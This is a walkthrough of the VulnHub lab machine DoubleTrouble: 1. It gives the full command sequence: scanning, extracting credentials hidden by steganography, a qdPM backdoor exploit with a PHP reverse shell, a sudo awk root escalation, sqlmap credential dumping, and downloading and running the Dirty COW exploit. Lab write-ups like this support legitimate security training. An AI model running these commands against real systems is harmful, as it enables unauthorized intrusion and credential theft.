# DoubleTrouble: 1 — CTF Walkthrough
 
> **Platform:** VulnHub
> **Target:** DoubleTrouble: 1
> **Difficulty:** Medium
> **Main areas:** Network Enumeration, Web Enumeration, Credential Discovery, Remote Code Execution, SQL Injection, Linux Privilege Escalation
> **Goal:** Gain initial access to the system, explore the nested virtual machine, escalate privileges to `root`, and obtain the final flag.
 
---
 
## Table of Contents
 
1. [Reconnaissance](#1-reconnaissance)
   - 1.1 Target machine discovery
   - 1.2 Port scanning and service identification
2. [Web Enumeration](#2-web-enumeration)
   - 2.1 Web directory discovery
   - 2.2 Web application exploration
3. [Credential Discovery](#3-credential-discovery)
   - 3.1 Analyzing the file `doubletrouble.jpg`
   - 3.2 Obtaining credentials
4. [Gaining Initial Access to the First VM](#4-gaining-initial-access-to-the-first-vm)
   - 4.1 Testing the obtained credentials
   - 4.2 Finding and using RCE
   - 4.3 Obtaining a Reverse Shell
   - 4.4 Privilege escalation via `awk`
   - 4.5 Obtaining and launching the nested VM
5. [Exploring the Second VM](#5-exploring-the-second-vm)
   - 5.1 Port scanning
   - 5.2 Analyzing the web form with Burp Suite
   - 5.3 SQL Injection and obtaining credentials
   - 5.4 Gaining access via SSH
6. [Privilege Escalation on the Second VM](#6-privilege-escalation-on-the-second-vm)
   - 6.1 Determining the kernel version
   - 6.2 Searching for the Dirty COW vulnerability
   - 6.3 Transferring and compiling the exploit
   - 6.4 Running the exploit and obtaining root access
7. [Obtaining the Root Flag](#7-obtaining-the-root-flag)
8. [Attack Chain Summary](#8-attack-chain-summary)
9. [Demonstrated Skills and Tools](#9-demonstrated-skills-and-tools)
10. [Conclusion](#10-conclusion)
 
---
 
## 1. Reconnaissance
 
### 1.1 Target machine discovery
 
To discover active devices on the local virtual network, we use the `netdiscover` utility.
 
```bash
sudo netdiscover -r 192.168.56.0/24
```
 
**Result:**
 
The target machine was discovered at the following IP address:
 
```text
Target IP: 192.168.56.117
```
 
> **Note:** The IP addresses of the attacking and target machines may differ depending on your virtual network configuration. In this walkthrough, `192.168.56.108` is used for Kali Linux, and `192.168.56.117` for the first target machine. The original write-up also mentioned the address `192.168.56.118`; before repeating the commands, you should verify the actual IP addresses in your own lab.
 
### 1.2 Port scanning and service identification
 
To discover open TCP ports, identify service versions, and run default NSE scripts, we perform a full Nmap scan.
 
```bash
sudo nmap -sC -sV -p- 192.168.56.117
```
 
![nmap](./src/nmap.png)
 
**Scan results:**
 
```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: qdPM | Login
```
 
Two open ports were found:
 
- `22/tcp` — SSH;
- `80/tcp` — HTTP, Apache web server.
 
The qdPM web application is hosted on the web server.
 
---
 
## 2. Web Enumeration
 
Let's navigate to `http://192.168.56.117` on port `80`.
 
![http page](./src/qdpmlogin.png)
 
**Result:** a qdPM web application authentication page was found.
 
### 2.1 Web directory discovery
 
To search for available web server directories and files, we use `dirb`.
 
```bash
dirb http://192.168.56.117
```
 
**Result:** the following directories were found:
 
```text
/backups
/uploads
/secret
```
 
![dirb result](./src/dirb.png)
 
Let's check each of them:
 
- `http://192.168.56.117/backups`
  The page appears empty.
 
- `http://192.168.56.117/uploads`
  The page contains an empty `/users` folder.
 
- `http://192.168.56.117/secret`
  A file named `doubletrouble.jpg` was found. Let's download it for further investigation.
 
```bash
wget http://192.168.56.117/secret/doubletrouble.jpg
```
 
![doubletrouble.jpg](./src/doubletrouble.png)
 
---
 
## 3. Credential Discovery
 
### 3.1 Analyzing the file `doubletrouble.jpg`
 
Let's try to extract hidden data using `steghide`:
 
```bash
steghide extract -sf doubletrouble.jpg
```
 
While running, the command asks for a `passphrase`. To find the password, we use the `stegseek` tool with the `rockyou.txt` wordlist.
 
```bash
stegseek doubletrouble.jpg /usr/share/wordlists/rockyou.txt
```
 
![stegseek command result](./src/passphraseJpg.png)
 
**Result:** a passphrase and the file `creds.txt` were found.
 
```text
passphrase: 92camaro
```
 
### 3.2 Obtaining credentials
 
Let's run the command to extract the hidden file and enter the found password `92camaro`:
 
```bash
steghide extract -sf doubletrouble.jpg
```
 
![cat creds.txt](./src/credstxt.png)
 
Let's view the contents of the obtained file:
 
```bash
cat creds.txt
```
 
**Result:**
 
The following credentials were found in the `creds.txt` file:
 
```text
otisrush@localhost.com
otis666
```
 
---
 
## 4. Gaining Initial Access to the First VM
 
### 4.1 Testing the obtained credentials
 
Let's try to use the found credentials to connect via SSH:
 
```bash
ssh otisrush@192.168.56.117
```
 
Password:
 
```text
otis666
```
 
**Result:**
 
```text
Permission denied
```
 
![ssh otis@192.168.56.117](./src/sshDenied.png)
 
So, the obtained credentials do not allow authentication via SSH.
 
Let's try using them on the qdPM login page:
 
```text
http://192.168.56.117
```
 
**Result:** successful authentication in the web application.
 
![qdPM login success](./src/qdPMloginSuccess.png)
 
### 4.2 Finding and using RCE
 
After successful authentication, let's check known vulnerabilities for the web application using `searchsploit`.
 
![searchsploit](./src/searchsploit.png)
 
Let's download the `47954.py` exploit for qdPM and try running it with the obtained credentials.
 
```bash
python3 47954.py -url http://192.168.56.117/ -u 'otisrush@localhost.com' -p 'otis666'
```
 
**Result:**
 
The script's output gives us a message about the path to the uploaded backdoor:
 
```text
Backdoor uploaded at - > http://192.168.56.117//uploads/users/?cmd=whoami
```
 
In this scenario, the vulnerability is used to upload a PHP file via the web application's functionality and subsequently execute commands on the server.
 
From the script's output, we can see that it points to the directory:
 
```text
/uploads/users/
```
 
This path was discovered earlier during the web directory search.
 
> **Note:** the script's message about uploading the backdoor does not by itself constitute final confirmation of command execution. To verify, you need to visit the specified endpoint and make sure the command actually executes.
 
Let's go to the `Details` section of the web application:
 
![Details](./src/details.png)
 
### 4.3 Obtaining a Reverse Shell
 
On Kali Linux, let's start a Netcat listener on port `444`:
 
```bash
nc -lvnp 444
```
 
Let's prepare a PHP Reverse Shell. For this, we use the example from [PentestMonkey](https://github.com/pentestmonkey/php-reverse-shell).
 
![download reverse shell](./src/downloadRevShell.png)
 
After setting up the Reverse Shell, let's navigate to:
 
```text
http://192.168.56.117/uploads/users
```
 
Let's run the uploaded PHP Reverse Shell file.
 
Let's check the Netcat listener on Kali Linux.
 
![Netcat listener on port 444](./src/ncat.png)
 
**Result:** a reverse connection from the target machine to Kali Linux was successfully established.
 
Thus, an interactive shell was obtained in the context of the `www-data` web server user.
 
![nc -lvnp 444](./src/revshellSuccess.png)
 
### 4.4 Privilege escalation via `awk`
 
Let's check which commands the `www-data` user can execute via `sudo`.
 
```bash
sudo -l
```
 
![sudo -l](./src/sudoL.png)
 
**Result:**
 
```text
User www-data may run the following commands on doubletrouble:
    (ALL : ALL) NOPASSWD: /usr/bin/awk
```
 
The `www-data` user has permission to run `/usr/bin/awk` as any user without a password.
 
Let's use information from [GTFOBins](https://gtfobins.org/gtfobins/awk/#shell).
 
![gtfobins.org](./src/gtofbins.png)
 
Let's run the command:
 
```bash
sudo awk 'BEGIN { system("/bin/bash") }'
```
 
**Result:** `root` privileges obtained.
 
![root access obtained](./src/rootAccess1.png)
 
### 4.5 Obtaining and launching the nested VM
 
Let's navigate to the `/home/root/` directory and check its contents.
 
A virtual machine file was found:
 
```text
doubletrouble.ova
```
 
![doubletrouble.ova](./src/dubltrublova.png)
 
Let's copy the file to the Apache web server directory so we can download it from Kali Linux.
 
```bash
cp doubletrouble.ova /var/www/html/
```
 
On Kali Linux, let's download the file:
 
```bash
curl http://192.168.56.117/doubletrouble.ova -o doubletrouble1.ova
```
 
![download OVA](./src/wgetova.png)
 
After downloading, let's import `doubletrouble1.ova` into VirtualBox and start the nested virtual machine.
 
To find its IP address, let's scan the local network:
 
```bash
sudo netdiscover -r 192.168.56.0/24
```
 
The second target machine was found at the address:
 
```text
192.168.56.119
```
 
---
 
## 5. Exploring the Second VM
 
### 5.1 Port scanning
 
Let's scan the second machine using Nmap:
 
```bash
nmap -sC -sV -p- 192.168.56.119 -v
```
 
![nmap inner machine](./src/nmap2.png)
 
**Open ports:**
 
```text
22/tcp open  ssh     OpenSSH 6.0p1 Debian 4+deb7u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.2.22 ((Debian))
```
 
SSH and HTTP were found. Let's navigate to the web page of the second machine.
 
![inner machine web](./src/web2.png)
 
On the page, we see an administrator login form. Since there are no visually obvious leads, let's check the HTTP requests using Burp Suite.
 
### 5.2 Analyzing the web form with Burp Suite
 
Let's intercept the request sent when interacting with the login form.
 
![burp suite request](./src/burpsuite.png)
 
Let's save the intercepted request to a file named `logon`.
 
### 5.3 SQL Injection and obtaining credentials
 
Let's use `sqlmap` to check the request for SQL Injection:
 
```bash
sqlmap -r logon --batch --level=5 --risk=3
```
 
![sqlmap](./src/sqlmap.png)
 
`sqlmap` confirmed the presence of a time-based blind SQL Injection in the `uname` parameter.
 
Let's continue investigating and check the available databases:
 
```bash
sqlmap -r logon -p uname --dbs --batch
```
 
Two databases were found.
 
![sqlmap databases](./src/databases.png)
 
Let's check the tables in the `doubletrouble` database:
 
```bash
sqlmap -r logon -p uname -D doubletrouble --tables --batch
```
 
Found the `users` table.
 
![sqlmap doubletrouble tables](./src/users.png)
 
Now let's check the structure of the `users` table:
 
```bash
sqlmap -r logon -p uname -D doubletrouble -T users --columns --batch
```
 
![sqlmap doubletrouble tables users](./src/userpass.png)
 
**Result:** two columns were found:
 
```text
username: varchar(255)
password: varchar(255)
```
 
Let's dump the table contents:
 
```bash
sqlmap -r logon -p uname -D doubletrouble -T users --dump --batch
```
 
![sqlmap doubletrouble tables users dump](./src/usernamepassfull.png)
 
The following credentials were obtained:
 
```text
+----------+----------+
| password | username |
+----------+----------+
| GfsZxc1  | montreux |
| ZubZub99 | clapton  |
+----------+----------+
```
 
### 5.4 Gaining access via SSH
 
Let's try to use the obtained credentials to connect to the second machine via SSH.
 
As a result, we managed to log in as the user `clapton`:
 
![ssh clapton](./src/claptonSSH.png)
 
A `user.txt` file was found in the user's home directory. Let's view its contents:
 
![cat user.txt](./src/usertxt.png)
 
**User Flag:**
 
```text
6CEA7A737C7C651F6DA7669109B5FB52
```
 
---
 
## 6. Privilege Escalation on the Second VM
 
### 6.1 Determining the kernel version
 
Let's check the operating system kernel version:
 
```bash
uname -a
```
 
![uname -a](./src/unamea.png)
 
Kernel information obtained:
 
```text
Debian 3.2.78-1
```
 
### 6.2 Searching for the Dirty COW vulnerability
 
After determining the kernel version, let's check known vulnerabilities for this version.
 
Among the potentially relevant vulnerabilities, **Dirty COW (CVE-2016-5195)** was found — a local privilege escalation vulnerability in the Linux kernel's Copy-on-Write mechanism.
 
> **Note:** the kernel version number alone does not confirm the presence of a vulnerability. Distributions may backport fixes without changing the main version number. In this walkthrough, the result of the exploitation is verified separately.
 
For further verification, let's use the Dirty COW exploit by `firefart`:
 
[GitHub — firefart/dirtycow](https://github.com/firefart/dirtycow/blob/master/dirty.c)
 
Let's download the source file `dirty.c` to the attacking Kali Linux machine.
 
### 6.3 Transferring and compiling the exploit
 
To transfer the file, let's use the Apache web server on Kali Linux.
 
First, let's copy `dirtycow.c` to the web server directory:
 
```bash
sudo cp dirtycow.c /var/www/html/
```
 
Now, on the second target machine, let's download the file from Kali Linux using `wget`:
 
```bash
wget http://192.168.56.108/dirtycow.c
```
 
Thus, the exploit's source code was transferred from the attacking machine to the target via HTTP.
 
Let's check that the downloaded file is present:
 
```bash
ls -l dirtycow.c
```
 
Let's compile the exploit:
 
```bash
gcc -pthread dirtycow.c -o dirty -lcrypt
```
 
After successful compilation, we get the executable file `dirty`.
 
### 6.4 Running the exploit and obtaining root access
 
Let's run the compiled exploit:
 
```bash
./dirty
```
 
The Dirty COW exploit uses the CVE-2016-5195 vulnerability to modify the system file `/etc/passwd` and create an account named `toor` with UID `0`.
 
![./dirty](./src/dirty.png)
 
> **Note:** the username `toor` is used in the original exploit by [firefart on GitHub](https://github.com/firefart/dirtycow/blob/master/dirty.c). In this version of the exploit, the changes affect `/etc/passwd`, not `/etc/shadow`.
 
After running the exploit, let's try switching to the created account:
 
```bash
su toor
```
 
Let's check the current privileges:
 
```bash
id
```
 
![su toor](./src/toor.png)
 
**Result:** provided the exploit ran successfully and the switch to the account with UID `0` succeeded, we obtain `root` privileges.
 
---
 
## 7. Obtaining the Root Flag
 
After obtaining root access, let's navigate to the `/root` directory and view the `root.txt` file.
 
![cat root.txt](./src/roottxt.png)
 
**Root Flag:**
 
```text
1B8EEA89EA92CECB931E3CC25AA8DE21
```
 
---
 
## 8. Attack Chain Summary
 
During the DoubleTrouble: 1 walkthrough, the following stages were completed:
 
1. Discovered the first target machine using `netdiscover`.
2. Performed a port scan and identified the available SSH and HTTP services.
3. During web enumeration, found the `/secret` directory and the `doubletrouble.jpg` file.
4. Using `stegseek`, found the passphrase and extracted the `creds.txt` file.
5. Used the obtained credentials to log in to the qdPM web application.
6. Used a qdPM exploit to upload a PHP file and obtain a reverse shell.
7. Obtained root access on the first VM through a `sudo` permission on `awk`.
8. Found the file `doubletrouble.ova`, downloaded it, and launched the nested virtual machine.
9. On the second VM, found a web form and intercepted the HTTP request using Burp Suite.
10. Using `sqlmap`, discovered a time-based blind SQL Injection and obtained credentials from the `users` table.
11. Used SSH to log in as the user `clapton` and obtained the User Flag.
12. Determined the kernel version and investigated the potential Dirty COW vulnerability (CVE-2016-5195).
13. Transferred the exploit's source code from Kali Linux via Apache, downloaded it with `wget`, compiled it, and ran it.
14. Obtained root access on the second VM and read the Root Flag.
 
---
 
## 9. Demonstrated Skills and Tools
 
### 9.1 Demonstrated Skills
 
- Network Enumeration and active host discovery.
- Port scanning and service version identification.
- Web Enumeration and hidden directory discovery.
- Steganography and extraction of hidden data from images.
- Credential Discovery.
- Web application analysis and use of known exploits.
- Remote Code Execution and obtaining a reverse shell.
- Linux Privilege Escalation through misconfigured `sudo` privileges.
- HTTP request analysis using Burp Suite.
- Discovery and exploitation of SQL Injection in a lab environment.
- System and Linux kernel version analysis.
- Research and use of the local Dirty COW vulnerability.
- File transfer between virtual machines via HTTP.
- Exploit compilation and execution on Linux.
 
### 9.2 Tools Used
 
| Tool | Purpose |
|---|---|
| `netdiscover` | Discovering active devices on the network |
| `nmap` | Port scanning and service identification |
| `dirb` | Web directory discovery |
| `wget` | File downloading |
| `steghide` | Extracting hidden data from images |
| `stegseek` | Finding the passphrase for steghide |
| `rockyou.txt` | Password wordlist |
| `searchsploit` | Searching for known exploits |
| `qdPM` | The web application under investigation |
| `Netcat` | Creating a reverse shell listener |
| `GTFOBins` | Finding ways to abuse unsafe system utility configurations |
| `awk` | Privilege escalation through an allowed `sudo` call |
| `VirtualBox` | Running the nested virtual machine |
| `Burp Suite` | Intercepting and analyzing HTTP requests |
| `sqlmap` | Discovering and exploiting SQL Injection |
| `SSH` | Remote connection to Linux |
| `gcc` | Compiling the exploit's source code |
| `Dirty COW` | Investigating the local vulnerability CVE-2016-5195 |
 
---
 
## 10. Conclusion
 
During the DoubleTrouble: 1 walkthrough, a sequential compromise chain across two virtual machines was demonstrated.
 
Initial access to the first machine was obtained through a vulnerability in the qdPM web application after discovering credentials hidden inside an image file. Further privilege escalation became possible due to overly broad `sudo` permissions for running `awk`.
 
After obtaining root access on the first machine, a nested virtual machine was discovered. Investigating it revealed an SQL Injection in the web form, allowed credentials to be obtained, and enabled login via SSH.
 
On the second machine, the potential Dirty COW vulnerability (CVE-2016-5195) was investigated; the exploit's source code was transferred, compiled, and run. As a result, root access was obtained along with the final flag.
 
### Key Security Takeaways
 
- Web applications and their components must be kept up to date.
- File uploads should be accompanied by type and content validation and secure storage.
- Credentials should not be stored in plaintext or in publicly accessible web resources.
- `sudo` privileges should be restricted according to the principle of least privilege.
- Web form parameters must be protected against SQL Injection using parameterized queries.
- Linux kernel updates should be applied promptly, and systems should be checked for fixes to known CVEs.
- Access to internal files and backups that may reveal infrastructure structure should be restricted.
 
---
 
**Platform:** VulnHub
**Machine:** DoubleTrouble: 1
**Status:** Completed
**Result:** Root Access Obtained